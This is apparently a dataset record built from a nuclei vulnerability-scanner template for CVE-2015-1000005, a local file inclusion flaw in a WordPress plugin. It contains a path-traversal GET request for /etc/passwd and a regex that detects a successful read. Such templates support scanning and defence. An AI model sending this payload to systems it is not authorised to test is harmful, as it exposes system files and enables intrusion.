# Slot: 46cc6adcdb5885ea
## Domain
security/nuclei/high

## Invariant
WordPress Candidate Application Form <= 1.3 - Local File Inclusion

## Context
tags: cve2015, cve, wpscan, wordpress, wp-plugin, lfi, wp, candidate-application-form_project, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2015/CVE-2015-1000005.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-content/plugins/candidate-application-form/downloadpdffile.php?fileName=../../../../../../../../../../etc/passwd']

## Gate
- regex part=body values=['root:[x*]:0:0'] cond=or
- status part=body values=[200] cond=or

## Embedding
7eQE9RD28wH6/QwB///88vQC+vwaARL88/0C5AfN/vkAABgB+QTmEwIEAwoB9/8E/AMY6QMN/PshBecRAwq/Dwwb9fTyAewFFCUgBQwACPn/EvH8Bvn8CBH0+s8KAuryIQDsf+EA9+scEPjyAQIV/v3b/e/zAPsKAfkQAvcLGg8ZIQMA8P4C8vsQEAD4B/EA7CjdEvb09CbeFgAGD/70EA8E+Tj71wcRCwMH9gz18gD1JQ8I/Af3Dfn7AfYFD+by5eYJCv7qE9waDQIS6wkC9gLv7AcVCPIL5BQVFe0B+JH1+gT56Qf85wkVBPsEBwQV6AsQ+fj28BAAIgwL5AIIBtsGAfAOAxEFAwPqGfYCAA8HC/sCCSLo6P/5+Qv8AwAIAQPsKff0EAfyBQf3/Ar7AQIKAQEUAvkZDvPp8/AL65cGFxT5+A3h6fnpDfr1Ag76ChXy8fw8BvoBBAoQAP//I/3+BAwAC/v2C+j29uAJDwcFBgP87hgXB+DzDAv4Bxj0

## Metadata
- source: marked
- severity: high
